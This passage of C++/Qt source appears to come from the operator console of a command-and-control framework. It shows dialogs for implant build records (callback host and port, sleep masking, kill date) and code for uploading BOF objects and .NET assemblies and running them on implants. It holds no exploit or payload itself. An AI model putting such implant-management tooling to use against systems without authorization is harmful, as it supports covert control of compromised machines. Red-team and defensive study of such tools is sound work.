    // byte count follows in parentheses.
    const auto humanSize = [](qint64 bytes) {
        if (bytes < 1024) {
            return QStringLiteral("%1 B").arg(bytes);
        }
        double value = double(bytes);
        static const char *const units[] = {"KiB", "MiB", "GiB", "TiB"};
        int unit = -1;
        while (value >= 1024.0 && unit < 3) {
            value /= 1024.0;
            ++unit;
        }
        return QStringLiteral("%1 %2")
            .arg(value, 0, 'f', 1)
            .arg(QLatin1String(units[unit]));
    };

    // Listener name from the cached listener rows (the server nulls
    // listener_id when the listener is deleted, so a null here just
    // means "unattributed"; a missing cache entry shows the raw id).
    QString listenerText;
    const QJsonValue listenerIdValue = payload.value(QStringLiteral("listener_id"));
    if (listenerIdValue.isNull() || listenerIdValue.isUndefined()) {
        listenerText = QStringLiteral("- (unattributed)");
    } else {
        const QString listenerId = listenerIdValue.toString();
        bool found = false;
        for (const QJsonValue &value : m_listeners) {
            const QJsonObject listener = value.toObject();
            if (listener.value(QStringLiteral("id")).toString() == listenerId) {
                listenerText = QStringLiteral("%1 (%2)")
                                   .arg(listener.value(QStringLiteral("name")).toString())
                                   .arg(listenerId);
                found = true;
                break;
            }
        }
        if (!found) {
            listenerText = QStringLiteral("%1 (no longer in cache)").arg(listenerId);
        }
    }

    const QString agentId = payload.value(QStringLiteral("agent_id")).toString();
    const QString name = payload.value(QStringLiteral("name")).toString();
    const QString transport = payload.value(QStringLiteral("transport")).toString();
    const QString dnsDomain = payload.value(QStringLiteral("dns_domain")).toString();
    const QString sleepTech = payload.value(QStringLiteral("sleep_tech")).toString();
    const QString sleepMask = payload.value(QStringLiteral("sleep_mask")).toString();
    const QString killDate = payload.value(QStringLiteral("kill_date")).toString();
    const qint64 size = payload.value(QStringLiteral("size")).toVariant().toLongLong();

    auto *form = new QFormLayout;
    // One selectable, word-wrapped label per field so any value can be
    // copied out of the dialog.
    const auto addField = [form](const QString &field, const QString &value) {
        auto *label = new QLabel(value);
        label->setTextInteractionFlags(Qt::TextSelectableByMouse);
        label->setWordWrap(true);
        form->addRow(field, label);
    };
    const auto addSection = [form](const QString &title) {
        auto *label = new QLabel(title);
        QFont font = label->font();
        font.setBold(true);
        label->setFont(font);
        form->addRow(label); // single-widget row: spans the form
    };

    addSection(QStringLiteral("Record"));
    addField(QStringLiteral("ID"), QString::number(id));
    addField(QStringLiteral("Status"), payload.value(QStringLiteral("status")).toString());
    addField(QStringLiteral("Listener"), listenerText);
    addField(QStringLiteral("Agent"),
             agentId.isEmpty() ? QStringLiteral("- (no check-in yet)") : agentId);
    addField(QStringLiteral("File name"),
             name.isEmpty() ? QStringLiteral("- (server default)") : name);
    addField(QStringLiteral("Artifact"), payload.value(QStringLiteral("artifact")).toString());
    addField(QStringLiteral("Architecture"), payload.value(QStringLiteral("arch")).toString());
    addField(QStringLiteral("Size"),
             QStringLiteral("%1 (%2 bytes)").arg(humanSize(size)).arg(size));
    addField(QStringLiteral("Created"), payload.value(QStringLiteral("created_at")).toString());

    addSection(QStringLiteral("Build config"));
    addField(QStringLiteral("Callback"),
             QStringLiteral("%1:%2")
                 .arg(payload.value(QStringLiteral("host")).toString())
                 .arg(QString::number(payload.value(QStringLiteral("port")).toDouble(),
                                      'f', 0)));
    addField(QStringLiteral("Transport"),
             dnsDomain.isEmpty() ? transport
                                 : QStringLiteral("%1 (zone: %2)").arg(transport, dnsDomain));
    addField(QStringLiteral("Sleep"),
             QStringLiteral("%1 s").arg(payload.value(QStringLiteral("sleep")).toInt()));
    addField(QStringLiteral("Jitter"),
             QStringLiteral("%1 %").arg(payload.value(QStringLiteral("jitter")).toInt()));
    addField(QStringLiteral("Sleep technique"),
             kSleepTechLabels.value(sleepTech, sleepTech));
    addField(QStringLiteral("Sleep mask"), kSleepMaskLabels.value(sleepMask, sleepMask));
    addField(QStringLiteral("Debug build"),
             payload.value(QStringLiteral("debug")).toBool()
                 ? QStringLiteral("yes — verbose stderr logging baked in")
                 : QStringLiteral("no"));
    addField(QStringLiteral("Kill date"),
             killDate.isEmpty() ? QStringLiteral("-") : killDate);

    // The compiler output tail (populated for failed builds; the row
    // selection already dumps it to the console).
    const QString log = payload.value(QStringLiteral("log")).toString();
    if (!log.isEmpty()) {
        addSection(QStringLiteral("Build log"));
        auto *logEdit = new QPlainTextEdit(log);
        logEdit->setReadOnly(true);
        logEdit->setMinimumHeight(140);
        logEdit->setMaximumHeight(220);
        form->addRow(logEdit); // full-width row under the "Build log" header
    }

    auto *buttons = new QDialogButtonBox(QDialogButtonBox::Close);
    buttons->button(QDialogButtonBox::Close)->setDefault(true);
    // The Close button carries the reject role; either way the dialog
    // just goes away.
    connect(buttons, &QDialogButtonBox::rejected, &dialog, &QDialog::accept);

    auto *root = new QVBoxLayout(&dialog);
    root->addLayout(form);
    root->addWidget(buttons);

    dialog.exec();
}

// ------------------------------------------------------- artifact libraries
//
// The BOFs and Dotnet tabs (docs/protocol.md "BOFs"/"Dotnet") are the
// same flow over different stored resources: a records table, an upload
// button, right-click row actions, and a selection debug line. Plan §3.4
// keeps ONE implementation of that flow
// (the *Artifact methods below), parameterised by the ArtifactLibrary
// descriptor; bofLibrary()/dotnetLibrary() are the per-resource
// parameter table — everything the two flows do differently (file
// filter, wording, API calls, run-command syntax) is declared there.

MainWindow::ArtifactLibrary MainWindow::bofLibrary()
{
    ArtifactLibrary lib;
    lib.table = m_bofsTable;
    lib.displayName = QStringLiteral("BOF");
    lib.selectedWhat = QStringLiteral("a BOF");
    lib.emptyFileMessage = QStringLiteral("object is empty");
    lib.dialogTitle = QStringLiteral("Upload BOF object");
    lib.fileFilter = QStringLiteral("COFF object files (*.obj *.o);;All files (*)");
    lib.commandWord = QStringLiteral("bof");
    lib.runHint = QStringLiteral("'bof %1' on the selected implant");
    lib.recordNoun = QStringLiteral("object");
    lib.upload = [this](const QString &name, const QByteArray &raw) {
        // The server enforces name uniqueness and the 1 MiB cap for BOFs
        // (docs/protocol.md "BOFs"); rejections surface as apiError lines.
        m_api.uploadBof(name, raw);
    };
    lib.remove = [this](qint64 bofId) { m_api.deleteBof(bofId); };
    lib.runCommand = [this](const QJsonObject &bof) {
        // `bof <id>` — a COFF object carries no execution mode.
        return QStringLiteral("bof %1")
            .arg(QString::number(bof.value(QStringLiteral("id")).toDouble(), 'f', 0));
    };
    return lib;
}

MainWindow::ArtifactLibrary MainWindow::dotnetLibrary(const QString &mode)
{
    ArtifactLibrary lib;
    lib.table = m_dotnetsTable;
    lib.displayName = QStringLiteral(".NET");
    lib.selectedWhat = QStringLiteral("a .NET file");
    lib.emptyFileMessage = QStringLiteral("file is empty");
    lib.dialogTitle = QStringLiteral("Upload .NET executable");
    lib.fileFilter = QStringLiteral("Executable files (*.exe *.dll);;All files (*)");
    lib.commandWord = QStringLiteral("dotnet");
    lib.runHint = QStringLiteral("'dotnet inline %1' (or subproc) on the selected implant");
    lib.recordNoun = QStringLiteral("file");
    lib.upload = [this](const QString &name, const QByteArray &raw) {
        // Name uniqueness is enforced server-side per (name, .NET version);
        // .NET uploads have NO size cap (docs/protocol.md "Dotnet").
        // Rejections surface as apiError lines.
        m_api.uploadDotnet(name, raw);
    };
    lib.remove = [this](qint64 dotnetId) { m_api.deleteDotnet(dotnetId); };
    lib.runCommand = [this, mode](const QJsonObject &dotnet) {
        // `dotnet <mode> <id>` — the execution mode is ALWAYS explicit
        // (inline|subproc); the run dialog picks it (docs/protocol.md
        // "Dotnet"). The id is unambiguous even when several versions of
        // one tool name are stored.
        return QStringLiteral("dotnet %1 %2")
            .arg(mode, QString::number(dotnet.value(QStringLiteral("id")).toDouble(),
                                                 'f', 0));
    };
    return lib;
}

// BOFs use the five original columns. Dotnet adds a sixth, .net version
// column; the population logic is otherwise identical.
void MainWindow::populateArtifactTable(QTableWidget *table, const QJsonArray &records,
                                       bool includeDotnetVersion)
{
    table->setRowCount(static_cast<int>(records.size()));
    int row = 0;
    for (const QJsonValue &value : records) {
        const QJsonObject record = value.toObject();
        const qint64 id = static_cast<qint64>(record.value(QStringLiteral("id")).toDouble());

        auto *idItem = new QTableWidgetItem(QString::number(id));
        idItem->setData(Qt::UserRole, QString::number(id));
        // The full record rides along so Run/Delete need no extra fetch.
        idItem->setData(Qt::UserRole + 1, QVariant::fromValue(record));
        table->setItem(row, 0, idItem);
        table->setItem(row, 1,
                         new QTableWidgetItem(record.value(QStringLiteral("name")).toString()));
        const QString sha = record.value(QStringLiteral("sha256")).toString();
        // Both artifact libraries show the full digest; the row's cached
        // record and selection debug line keep it available too.
        table->setItem(row, 2, new QTableWidgetItem(sha));
        table->setItem(
            row, 3,
            new QTableWidgetItem(QString::number(record.value(QStringLiteral("size")).toDouble(),
                                                 'f', 0)));
        table->setItem(row, 4,
                         new QTableWidgetItem(record.value(QStringLiteral("created_at")).toString()));
        if (includeDotnetVersion) {
            const QString version =
                record.value(QStringLiteral("dotnet_version")).toString();
            table->setItem(row, 5, new QTableWidgetItem(
                                       version.isEmpty() ? QStringLiteral("N/A") : version));
        }
        row++;
    }
}

// The selected record's full row — it rides along on column 0's
// UserRole+1 (populateArtifactTable), so Run/Delete need no extra
// fetch. Both libraries select the same way.
QJsonObject MainWindow::selectedArtifactRecord(QTableWidget *table)
{
    if (!table || table->currentRow() < 0) {
        return {};
    }
    QTableWidgetItem *item = table->item(table->currentRow(), 0);
    if (!item) {
        return {};
    }
    return item->data(Qt::UserRole + 1).toJsonObject();
}

// Upload flow: connection guard → file pick → read → empty check → API
// call → "uploading..." notice. The per-resource parts (dialog title and
// filter, empty-file wording, the API call itself) all live in the
// descriptor.
void MainWindow::uploadArtifact(const ArtifactLibrary &lib)
{
    if (!requireConnection(statusMessageSink(), m_api.isConfigured())) {
        return;
    }
    const QString path =
        QFileDialog::getOpenFileName(this, lib.dialogTitle, QString(), lib.fileFilter);
    if (path.isEmpty()) {
        return;
    }
    QFile file{path};
    if (!file.open(QIODevice::ReadOnly)) {
        showStatusMessage(QStringLiteral("could not read %1").arg(path),
                          kStatusNoticeMs);
        return;
    }
    const QByteArray raw = file.readAll();
    file.close();
    if (raw.isEmpty()) {
        showStatusMessage(lib.emptyFileMessage, kStatusNoticeMs);
        return;
    }
    // Name after the file. Rejections — duplicate name/version pairs, and for
    // BOFs the 1 MiB cap (.NET has none; docs/protocol.md) — surface as
    // apiError lines from the API client.
    lib.upload(QFileInfo{path}.fileName(), raw);
    showStatusMessage(QStringLiteral("uploading %1...").arg(QFileInfo{path}.fileName()),
                      kStatusNoticeMs);
}

// Run-on-implant flow: record + agent guards, then the typed-command
// path. The descriptor builds the command (`bof <id>` vs `dotnet <mode>
// <id>`), so echo, dispatch matching and console rendering come free.
void MainWindow::runSelectedArtifact(const ArtifactLibrary &lib)
{
    const QJsonObject record = selectedArtifactRecord(lib.table);
    if (!requireSelection(statusMessageSink(), !record.isEmpty(), lib.selectedWhat)) {
        return;
    }
    if (!requireSelection(statusMessageSink(), !m_selectedAgentId.isEmpty(),
                          QStringLiteral("an agent"))) {
        return;
    }
    runCommandLine(lib.runCommand(record));
}

// Delete flow: record guard → confirmDestructive → API delete. The
// confirmation names the record and what losing it costs; the record
// noun ("object"/"file") is per-resource prose.
void MainWindow::deleteArtifact(const ArtifactLibrary &lib)
{
    const QJsonObject record = selectedArtifactRecord(lib.table);
    if (!requireSelection(statusMessageSink(), !record.isEmpty(), lib.selectedWhat)) {
        return;
    }
    const qint64 id = static_cast<qint64>(record.value(QStringLiteral("id")).toDouble());
    if (confirmDestructive(
            this, QStringLiteral("Delete %1").arg(lib.displayName),
            QStringLiteral("Delete %1 %2 (%3)? Tasks referencing "
                           "it will dispatch without the %4 and "
                           "fail on the implant.")
                .arg(lib.displayName, QString::number(id),
                     record.value(QStringLiteral("name")).toString(), lib.recordNoun))) {
        lib.remove(id);
    }
}

// Selection debug line: the record's full identity once per selection
// (the sha256 is elided in the table, and "run this" needs the name for
// the command). The run-with clause is per-resource — BOFs always run
// bare, .NET states its explicit mode; %1 in the hint is the record id.
void MainWindow::onArtifactRowChanged(const ArtifactLibrary &lib, int row)
{
    if (row < 0) {
        return;
    }
    const QJsonObject record = selectedArtifactRecord(lib.table);
    if (record.isEmpty()) {
        return;
    }
    const QString id =
        QString::number(record.value(QStringLiteral("id")).toDouble(), 'f', 0);
    appendConsole(QStringLiteral("%1 %2: %3 (%4 bytes, sha256 %5) — run with %6")
                      .arg(lib.commandWord, id,
                           record.value(QStringLiteral("name")).toString(),
                           QString::number(record.value(QStringLiteral("size")).toDouble(),
                                           'f', 0),
                           record.value(QStringLiteral("sha256")).toString(),
                           lib.runHint.arg(id)),
                  kLogDebug);
}

// -------------------------------------------------------------------- bofs
//
// Stored COFF objects (docs/protocol.md "BOFs"). Upload, Info, Delete and
// Run-on-implant all live in the table's right-click menu; the toolbar
// keeps only Refresh / Upload. Run asks for the target agent id, then rides
// the normal typed-command path (`bof <id>`).

void MainWindow::refreshBofs()
{
    if (!m_api.isConfigured()) {
        return;
    }
    m_api.listBofs();
}

void MainWindow::onBofsReceived(const QJsonArray &bofs)
{
    m_bofs = bofs; // cached for the `bof <name>` command resolution
    updateStatusCounts();
    populateArtifactTable(m_bofsTable, bofs);
}

void MainWindow::uploadBof()
{
    uploadArtifact(bofLibrary());
}

void MainWindow::showBofsMenu(const QPoint &pos)
{
    QTableWidgetItem *item = m_bofsTable->itemAt(pos);
    if (!item) {
        return;
    }
    // The menu applies to the row under the cursor: select it first so the
    // shared delete/run flows target the right record.
    m_bofsTable->setCurrentCell(item->row(), 0);
    const QJsonObject record = selectedArtifactRecord(m_bofsTable);
    const qint64 id = static_cast<qint64>(record.value(QStringLiteral("id")).toDouble());

    QMenu menu(this);
    auto *infoAction = menu.addAction(QStringLiteral("Info"));
    infoAction->setToolTip(QStringLiteral("Parsed COFF info: header, sections, symbols, imports and relocations"));
    connect(infoAction, &QAction::triggered, this, [this, id]() {
        m_api.getBofInfo(id);
    });
    auto *deleteAction = menu.addAction(QStringLiteral("Delete"));
    connect(deleteAction, &QAction::triggered, this, &MainWindow::deleteBof);
    auto *runAction = menu.addAction(QStringLiteral("Run on implant..."));
    runAction->setToolTip(QStringLiteral("Choose the target agent id"));
    connect(runAction, &QAction::triggered, this, &MainWindow::runSelectedBof);
    menu.exec(m_bofsTable->viewport()->mapToGlobal(pos));
}

void MainWindow::onBofInfoReceived(qint64, const QJsonObject &info)
{
    showBofInfo(info);
}

void MainWindow::showBofInfo(const QJsonObject &info)
{
    const QJsonObject bof = info.value(QStringLiteral("bof")).toObject();
    const QJsonObject coff = info.value(QStringLiteral("coff")).toObject();
    const QString name = bof.value(QStringLiteral("name")).toString();

    QDialog dialog(this);
    dialog.setObjectName(QStringLiteral("bofInfoDialog"));
    frameDialog(&dialog, QStringLiteral("COFF info — %1").arg(name));

    auto *tabs = new QTabWidget;
    tabs->setMinimumSize(760, 460);

    // Same read-only table-tab treatment as the Dotnet info dialog.
    auto addTableTab = [&](const QString &title, const QStringList &headers,
                           const QList<QStringList> &rows, const QString &emptyText) {
        auto *page = new QWidget;
        auto *layout = new QVBoxLayout(page);
        auto *table = new QTableWidget(static_cast<int>(rows.size()),
                                       static_cast<int>(headers.size()));
        table->setHorizontalHeaderLabels(headers);
        table->setEditTriggers(QAbstractItemView::NoEditTriggers);
        table->setSelectionBehavior(QAbstractItemView::SelectRows);
        table->horizontalHeader()->setStretchLastSection(true);
        table->verticalHeader()->setVisible(false);
        if (rows.isEmpty()) {
            showTableEmptyState(table, emptyText);
        } else {
            for (int row = 0; row < rows.size(); ++row) {
                for (int column = 0; column < static_cast<int>(rows.at(row).size()); ++column) {
                    table->setItem(row, column, new QTableWidgetItem(rows.at(row).at(column)));
                }
            }
            table->resizeColumnsToContents();
        }
        layout->setContentsMargins(0, 0, 0, 0);
        layout->addWidget(table);
        tabs->addTab(page, title);
    };

    const auto hex = [](const QJsonValue &value) {
        return QStringLiteral("0x%1")
            .arg(QString::number(value.toVariant().toLongLong(), 16).toUpper());
    };
    const auto number = [](const QJsonValue &value) {
        return QString::number(value.toVariant().toLongLong(), 'f', 0);
    };

    QList<QStringList> summary;
    summary << QStringList{QStringLiteral("ID"), number(bof.value(QStringLiteral("id")))}
            << QStringList{QStringLiteral("Name"), name}
            << QStringList{QStringLiteral("Size"),
                           QStringLiteral("%1 (%2)")
                               .arg(humanSize(static_cast<qint64>(bof.value(QStringLiteral("size")).toDouble())),
                                    exactBytesText(static_cast<qint64>(bof.value(QStringLiteral("size")).toDouble())))}
            << QStringList{QStringLiteral("Created"), bof.value(QStringLiteral("created_at")).toString()}
            << QStringList{QStringLiteral("SHA256"), bof.value(QStringLiteral("sha256")).toString()};
    if (coff.value(QStringLiteral("valid")).toBool()) {
        summary << QStringList{QStringLiteral("Machine"), coff.value(QStringLiteral("machine")).toString()}
                << QStringList{QStringLiteral("Loader supported"),
                               coff.value(QStringLiteral("loader_supported")).toBool() ? QStringLiteral("yes — x64 COFF") : QStringLiteral("no — implant loader accepts x64 only")}
                << QStringList{QStringLiteral("Timestamp"), coff.value(QStringLiteral("timestamp_utc")).toString()}
                << QStringList{QStringLiteral("Characteristics"), hex(coff.value(QStringLiteral("characteristics")))}
                << QStringList{QStringLiteral("Optional header size"), number(coff.value(QStringLiteral("size_of_optional_header")))}
                << QStringList{QStringLiteral("Sections"), number(coff.value(QStringLiteral("number_of_sections")))}
                << QStringList{QStringLiteral("Symbols"), number(coff.value(QStringLiteral("number_of_symbols")))}
                << QStringList{QStringLiteral("Imports"), number(coff.value(QStringLiteral("number_of_imports")))}
                << QStringList{QStringLiteral("Relocations"), number(coff.value(QStringLiteral("number_of_relocations")))}
                << QStringList{QStringLiteral("Image size"), number(coff.value(QStringLiteral("image_size")))}
                << QStringList{QStringLiteral("go entry point"),
                               coff.value(QStringLiteral("has_go_entry")).toBool() ? QStringLiteral("yes") : QStringLiteral("no")};
        const QJsonObject entry = coff.value(QStringLiteral("entry_point")).toObject();
        if (!entry.isEmpty()) {
            summary << QStringList{QStringLiteral("Entry section"), number(entry.value(QStringLiteral("section")))}
                    << QStringList{QStringLiteral("Entry value"), number(entry.value(QStringLiteral("value")))};
        }
    } else {
        summary << QStringList{QStringLiteral("COFF parse"), QStringLiteral("failed or not a COFF object")};
    }
    addTableTab(QStringLiteral("Summary"), {QStringLiteral("Field"), QStringLiteral("Value")},
                summary, QStringLiteral("No summary"));

    QList<QStringList> symbolRows;
    const QJsonArray symbols = coff.value(QStringLiteral("symbols")).toArray();
    for (const QJsonValue &value : symbols) {
        const QJsonObject symbol = value.toObject();
        symbolRows << QStringList{
            number(symbol.value(QStringLiteral("index"))),
            symbol.value(QStringLiteral("name")).toString(),
            number(symbol.value(QStringLiteral("section"))),
            symbol.value(QStringLiteral("section_name")).toString(),
            number(symbol.value(QStringLiteral("value"))),
            number(symbol.value(QStringLiteral("type"))),
            symbol.value(QStringLiteral("storage_name")).toString()};
    }
    addTableTab(QStringLiteral("Symbols"),
                {QStringLiteral("Index"), QStringLiteral("Name"), QStringLiteral("Section"),
                 QStringLiteral("Section name"), QStringLiteral("Value"),
                 QStringLiteral("Type"), QStringLiteral("Storage")},
                symbolRows, QStringLiteral("No symbols"));

    QList<QStringList> importRows;
    const QJsonArray imports = coff.value(QStringLiteral("imports")).toArray();
    for (const QJsonValue &value : imports) {
        const QJsonObject import = value.toObject();
        importRows << QStringList{
            import.value(QStringLiteral("name")).toString(),
            number(import.value(QStringLiteral("value"))),
            number(import.value(QStringLiteral("type")))};
    }
    addTableTab(QStringLiteral("Imports"),
                {QStringLiteral("Name"), QStringLiteral("Value"), QStringLiteral("Type")},
                importRows, QStringLiteral("No undefined imports"));

    QList<QStringList> sectionRows;
    const QJsonArray sections = coff.value(QStringLiteral("sections")).toArray();
    for (const QJsonValue &value : sections) {
        const QJsonObject section = value.toObject();
        sectionRows << QStringList{
            section.value(QStringLiteral("name")).toString(),
            number(section.value(QStringLiteral("virtual_size"))),
            number(section.value(QStringLiteral("virtual_address"))),
            number(section.value(QStringLiteral("size_of_raw_data"))),
            hex(section.value(QStringLiteral("pointer_to_raw_data"))),
            hex(section.value(QStringLiteral("pointer_to_relocations"))),
            number(section.value(QStringLiteral("number_of_relocations"))),
            number(section.value(QStringLiteral("number_of_line_numbers"))),
            hex(section.value(QStringLiteral("characteristics"))),
            number(section.value(QStringLiteral("layout_offset")))};
    }
    addTableTab(QStringLiteral("Sections"),
                {QStringLiteral("Name"), QStringLiteral("VSize"), QStringLiteral("VAddr"),
                 QStringLiteral("Raw size"), QStringLiteral("Raw pointer"),
                 QStringLiteral("Reloc pointer"), QStringLiteral("Relocs"),
                 QStringLiteral("Lines"), QStringLiteral("Characteristics"),
                 QStringLiteral("Layout offset")},
                sectionRows, QStringLiteral("No sections"));

    QList<QStringList> relocationRows;
    const QJsonArray relocations = coff.value(QStringLiteral("relocations")).toArray();
    for (const QJsonValue &value : relocations) {
        const QJsonObject relocation = value.toObject();
        relocationRows << QStringList{
            relocation.value(QStringLiteral("section")).toString(),
            number(relocation.value(QStringLiteral("offset"))),
            number(relocation.value(QStringLiteral("type"))),
            relocation.value(QStringLiteral("type_name")).toString(),
            number(relocation.value(QStringLiteral("symbol_index"))),
            relocation.value(QStringLiteral("symbol")).toString()};
    }
    addTableTab(QStringLiteral("Relocations"),
                {QStringLiteral("Section"), QStringLiteral("Offset"),
                 QStringLiteral("Type"), QStringLiteral("Type name"),
                 QStringLiteral("Symbol index"), QStringLiteral("Symbol")},
                relocationRows, QStringLiteral("No relocations"));

    auto *buttons = new QDialogButtonBox(QDialogButtonBox::Close);
    buttons->button(QDialogButtonBox::Close)->setDefault(true);
    connect(buttons, &QDialogButtonBox::rejected, &dialog, &QDialog::accept);

    auto *root = new QVBoxLayout(&dialog);
    root->addWidget(tabs);
    root->addWidget(buttons);
    dialog.resize(840, 560);
    dialog.exec();
}

void MainWindow::runSelectedBof()
{
    const QJsonObject record = selectedArtifactRecord(m_bofsTable);
    if (!requireSelection(statusMessageSink(), !record.isEmpty(),
                          QStringLiteral("a BOF"))) {
        return;
    }

    QDialog dialog(this);
    dialog.setObjectName(QStringLiteral("bofRunDialog"));
    frameDialog(&dialog, QStringLiteral("Run BOF"));

    auto *form = new QFormLayout;
    auto *fileLabel = new QLabel(QStringLiteral("%1  (#%2)")
                                     .arg(record.value(QStringLiteral("name")).toString(),
                                          QString::number(record.value(QStringLiteral("id")).toDouble(), 'f', 0)));
    fileLabel->setTextInteractionFlags(Qt::TextSelectableByMouse);
    fileLabel->setWordWrap(true);
    form->addRow(QStringLiteral("Object"), fileLabel);

    auto *agentEdit = new QLineEdit;
    agentEdit->setObjectName(QStringLiteral("bofRunAgentEdit"));
    agentEdit->setText(m_selectedAgentId);
    agentEdit->setPlaceholderText(QStringLiteral("agent id"));
    agentEdit->setToolTip(QStringLiteral("The implant that receives the bof task"));
    form->addRow(QStringLiteral("Agent id"), agentEdit);

    auto *hint = new QLabel(QStringLiteral(
        "The stored object's raw bytes ride to the implant when the task "
        "dispatches. Command-bar arguments can add a bof_pack schema and "
        "typed argv."));
    hint->setWordWrap(true);

    auto *buttons = makeOkCancelBox(&dialog);
    buttons->button(QDialogButtonBox::Ok)->setObjectName(QStringLiteral("bofRunOkButton"));
    buttons->button(QDialogButtonBox::Cancel)->setObjectName(QStringLiteral("bofRunCancelButton"));
    connect(buttons, &QDialogButtonBox::accepted, &dialog, &QDialog::accept);

    auto *root = new QVBoxLayout(&dialog);
    root->addLayout(form);
    root->addWidget(hint);
    root->addWidget(buttons);

    if (dialog.exec() != QDialog::Accepted) {
        return;
    }

    const QString agentId = agentEdit->text().trimmed();
    if (agentId.isEmpty()) {
        showStatusMessage(QStringLiteral("enter an agent id"), kStatusGuardMs);
        return;
    }
    if (agentId != m_selectedAgentId) {
        selectAgentRow(agentId);
        if (selectedAgentId() != agentId) {
            scheduleAgentRefresh();
            showStatusMessage(QStringLiteral("unknown agent '%1'").arg(agentId),
                              kStatusGuardMs);
            return;
        }
    }
    // Back through the typed-command path so the dispatch is echoed and
    // registered exactly like `bof <id>`.
    runCommandLine(bofLibrary().runCommand(record));
}

void MainWindow::deleteBof()
{
    deleteArtifact(bofLibrary());
}

void MainWindow::onBofRowChanged(int row, int)
{
    onArtifactRowChanged(bofLibrary(), row);
}

// ------------------------------------------------------------------ dotnets
//
// Stored .NET executables (docs/protocol.md "Dotnet"). Upload, Info,
// Delete and Run-on-implant all live in the table's right-click menu; the
// toolbar keeps only Refresh / Upload. Run asks for the explicit execution
// mode and target agent id, then rides the normal typed-command path.

void MainWindow::refreshDotnets()
{
    if (!m_api.isConfigured()) {
        return;
    }
    m_api.listDotnets();
}

void MainWindow::onDotnetsReceived(const QJsonArray &dotnets)
{
    m_dotnets = dotnets; // cached for the `dotnet <mode> <name>` resolution
    updateStatusCounts();
    populateArtifactTable(m_dotnetsTable, dotnets, true);
}

void MainWindow::uploadDotnet()
{
    uploadArtifact(dotnetLibrary());
}

void MainWindow::showDotnetsMenu(const QPoint &pos)
{
    QTableWidgetItem *item = m_dotnetsTable->itemAt(pos);
    if (!item) {
        return;
    }
    // The menu applies to the row under the cursor: select it first so the
    // shared delete/run flows target the right record.
    m_dotnetsTable->setCurrentCell(item->row(), 0);
    const QJsonObject record = selectedArtifactRecord(m_dotnetsTable);
    const qint64 id = static_cast<qint64>(record.value(QStringLiteral("id")).toDouble());

    QMenu menu(this);
    auto *infoAction = menu.addAction(QStringLiteral("Info"));
    infoAction->setToolTip(QStringLiteral("Parsed PE info: headers, sections, imports, exports and .NET metadata"));
    connect(infoAction, &QAction::triggered, this, [this, id]() {
        m_api.getDotnetInfo(id);
    });
    auto *deleteAction = menu.addAction(QStringLiteral("Delete"));
    connect(deleteAction, &QAction::triggered, this, &MainWindow::deleteDotnet);
    auto *runAction = menu.addAction(QStringLiteral("Run on implant..."));
    runAction->setToolTip(QStringLiteral("Choose the execution mode and target agent id"));
    connect(runAction, &QAction::triggered, this, &MainWindow::runSelectedDotnet);
    menu.exec(m_dotnetsTable->viewport()->mapToGlobal(pos));
}

void MainWindow::onDotnetInfoReceived(qint64, const QJsonObject &info)
{
    showDotnetInfo(info);
}

void MainWindow::showDotnetInfo(const QJsonObject &info)
{
    const QJsonObject dotnet = info.value(QStringLiteral("dotnet")).toObject();
    const QJsonObject pe = info.value(QStringLiteral("pe")).toObject();
    const QString name = dotnet.value(QStringLiteral("name")).toString();
    const qint64 id = static_cast<qint64>(dotnet.value(QStringLiteral("id")).toDouble());

    QDialog dialog(this);
    dialog.setObjectName(QStringLiteral("dotnetInfoDialog"));
    frameDialog(&dialog, QStringLiteral("PE info — %1").arg(name));

    auto *tabs = new QTabWidget;
    tabs->setMinimumSize(760, 460);

    // One table-tab builder keeps the six pages visually identical. Empty
    // pages use the shared centered empty state rather than a blank grid.
    auto addTableTab = [&](const QString &title, const QStringList &headers,
                           const QList<QStringList> &rows, const QString &emptyText) {
        auto *page = new QWidget;
        auto *layout = new QVBoxLayout(page);
        auto *table = new QTableWidget(static_cast<int>(rows.size()),
                                       static_cast<int>(headers.size()));
        table->setHorizontalHeaderLabels(headers);
        table->setEditTriggers(QAbstractItemView::NoEditTriggers);
        table->setSelectionBehavior(QAbstractItemView::SelectRows);
        table->horizontalHeader()->setStretchLastSection(true);
        table->verticalHeader()->setVisible(false);
        if (rows.isEmpty()) {
            showTableEmptyState(table, emptyText);
        } else {
            for (int row = 0; row < rows.size(); ++row) {
                for (int column = 0; column < static_cast<int>(rows.at(row).size()); ++column) {
                    table->setItem(row, column, new QTableWidgetItem(rows.at(row).at(column)));
                }
            }
            table->resizeColumnsToContents();
        }
        layout->setContentsMargins(0, 0, 0, 0);
        layout->addWidget(table);
        tabs->addTab(page, title);
    };

    const auto hex = [](const QJsonValue &value) {
        return QStringLiteral("0x%1")
            .arg(QString::number(value.toVariant().toLongLong(), 16).toUpper());
    };
    const auto number = [](const QJsonValue &value) {
        return QString::number(value.toVariant().toLongLong(), 'f', 0);
    };

    QList<QStringList> summary;
    summary << QStringList{QStringLiteral("ID"), number(dotnet.value(QStringLiteral("id")))}
            << QStringList{QStringLiteral("Name"), name}
            << QStringList{QStringLiteral(".NET version"),
                           dotnet.value(QStringLiteral("dotnet_version")).toString().isEmpty()
                               ? QStringLiteral("N/A")
                               : dotnet.value(QStringLiteral("dotnet_version")).toString()}
            << QStringList{QStringLiteral("Size"),
                           QStringLiteral("%1 (%2)")
                               .arg(humanSize(static_cast<qint64>(dotnet.value(QStringLiteral("size")).toDouble())),
                                    exactBytesText(static_cast<qint64>(dotnet.value(QStringLiteral("size")).toDouble())))}
            << QStringList{QStringLiteral("Created"), dotnet.value(QStringLiteral("created_at")).toString()}
            << QStringList{QStringLiteral("SHA256"), dotnet.value(QStringLiteral("sha256")).toString()};
    if (pe.value(QStringLiteral("valid")).toBool()) {
        summary << QStringList{QStringLiteral("PE format"), pe.value(QStringLiteral("optional_format")).toString()}
                << QStringList{QStringLiteral("Machine"), pe.value(QStringLiteral("machine")).toString()}
                << QStringList{QStringLiteral("Managed"), pe.value(QStringLiteral("managed")).toBool() ? QStringLiteral("yes") : QStringLiteral("no")}
                << QStringList{QStringLiteral("Subsystem"), pe.value(QStringLiteral("subsystem_name")).toString()}
                << QStringList{QStringLiteral("Timestamp"), pe.value(QStringLiteral("timestamp_utc")).toString()}
                << QStringList{QStringLiteral("Entry point"), hex(pe.value(QStringLiteral("entry_point_rva")))}
                << QStringList{QStringLiteral("Image base"), hex(pe.value(QStringLiteral("image_base")))}
                << QStringList{QStringLiteral("Size of image"), number(pe.value(QStringLiteral("size_of_image")))}
                << QStringList{QStringLiteral("Sections"), number(pe.value(QStringLiteral("number_of_sections")))};
    } else {
